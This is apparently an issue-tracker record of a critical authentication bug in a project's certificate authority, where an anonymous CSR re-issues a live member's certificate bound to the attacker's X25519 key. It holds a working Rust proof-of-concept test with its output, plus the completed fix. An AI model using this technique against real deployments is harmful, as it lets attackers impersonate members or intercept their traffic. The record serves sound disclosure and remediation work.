---
# wf-kb4a
title: 'fix(auth): an anonymous SubmitCsr re-issues a live member''s certificate with the caller''s X25519 key'
status: completed
type: bug
priority: critical
tags:
    - type::security
    - found-by::pentest
    - area::auth
created_at: 2026-12-31T00:51:52Z
updated_at: 2026-12-31T04:47:24Z
---

Backfilled from the penetration-tester's run 2026-12-30/162605-work-pentest, which held this finding back under the old disclosure rule (see #683).

**Attacker:** a management client at the enrollment tier (no certificate), on the provider's `SubmitCsr`. The deployed CA serves it on the management API it exposes to the internet. The attacker needs only the victim's public Ed25519 key, which every OGM and certificate carries. On a provider with `enrollment_token` set, they also need that token.

**Impact:**
- The attacker submits a CSR naming the victim's Ed25519 key, the victim's address and the attacker's own X25519 key. The address check passes, because the address really does derive from that Ed25519 key.
- The victim already holds a live certificate, so `submit_csr` takes the "live holder, same key" path and signs at once (`libs/wayfinder-server/src/authority.rs:2366-2381`). It skips operator approval even with `auto_approve: false`.
- The CA returns a validly signed certificate binding the victim's Ed25519 key and address to the attacker's X25519 key.
- That certificate replaces the victim's row in the CA's issued log (one row is left for that address).
- No step asks the caller to prove they hold the Ed25519 private key.

**Why it works:** `live_holder` (`authority.rs:794`) compares only `ed_pubkey`. Its re-issue arm passes the caller-supplied X25519 key straight to `self.issue(mac, ed, x, …)`. The mesh-renewal path (`renew_holder`) does check proof of possession.

**Proof of concept**, run against 3936f50 with a local `CertAuthority` only. Save as `libs/wayfinder-server/tests/pentest_poc_scratch.rs`, then run `cargo nextest run -p wayfinder-server --test pentest_poc_scratch --no-capture`:

```rust
//! SCRATCH PoC — not committed.
use wayfinder::config::ProviderConfig;
use wayfinder_auth::{Keypair, MembershipCert};
use wayfinder_protos::service::CsrOutcome;
use wayfinder_server::{CertAuthority, MeshAuthority};

#[test]
fn poc_swap_x25519_of_live_holder_without_its_ed_key() {
    let cfg = ProviderConfig {
        root_seed_path: String::new(), mesh_id: 0xABCD, cert_ttl_secs: 7 * 24 * 3600,
        enrollment_token: None, auto_approve: false, allow_unbounded_cert_ttl: false,
        pending_ttl_secs: 600, state_path: None, headscale: None,
    };
    let mut ca = CertAuthority::from_config(&[1; 32], &cfg).unwrap();
    ca.set_now_unix(1_800_000_000);
    let victim = Keypair::from_seed(&[2; 32]);
    let mac = victim.derived_mac().0;
    assert!(matches!(ca.submit_csr(&mac, &victim.ed_pubkey(), &victim.x_pubkey(), "").unwrap(), CsrOutcome::Pending));
    ca.approve_csr(&mac, None).unwrap();
    let attacker = Keypair::from_seed(&[9; 32]);
    let out = ca.submit_csr(&mac, &victim.ed_pubkey(), &attacker.x_pubkey(), "").unwrap();
    let CsrOutcome::Issued(data) = out else { panic!("not issued: {out:?}") };
    let cert = MembershipCert::from_bytes(&data.cert).unwrap();
    println!("issued without approval: mac={:02x?} ed==victim:{} x==attacker:{}",
        cert.node_mac, cert.ed_pubkey == victim.ed_pubkey(), cert.x_pubkey == attacker.x_pubkey());
    assert_eq!(cert.x_pubkey, attacker.x_pubkey());
    let rows = ca.list_certs();
    println!("issued log rows for mac: {}", rows.iter().filter(|r| r.node_mac == mac.to_vec()).count());
}
```

Output:

```
issued without approval: mac=[96, af, 85, cb, 37, 7b] ed==victim:true x==attacker:true
issued log rows for mac: 1
test poc_swap_x25519_of_live_holder_without_its_ed_key ... ok
```

**Limits (not shown):** the run did not show that a mesh node accepts the swapped certificate for the victim. The rest of the run's limits list was cut off in its transcript view.

**Fix direction (for the owner):** require proof of possession of the Ed25519 key on the live-holder re-issue path, as `renew_holder` does, or refuse a changed X25519 key there.

## Summary of Changes

The CA now records each certificate's X25519 key in its issued log (`IssuedCertData::x_pubkey`, persisted as an additive `IssuedRecord::x_pubkey`, `None` for older rows). `submit_csr`'s live-holder arm re-issues on the spot only when the request's X25519 key is the one on file (`libs/wayfinder-server/src/authority.rs:2378`); otherwise it refuses in the existing different-key wording and parks nothing. A row with no key on file fails closed there, and its holder renews over the mesh (`renew_holder`, which proves the Ed25519 key and rewrites the row). The PoC is pinned as `a_csr_cannot_swap_a_live_holders_x25519_key`, under both `auto_approve` settings. This runs wherever a provider answers `SubmitCsr`: `libs/wayfinder-server/src/authority_task.rs:472` calls `CertAuthority::submit_csr`. The arms that still sign an unproven key (lapsed or new MACs under `auto_approve`, and the first-come held slot) are filed as wf-urxh.
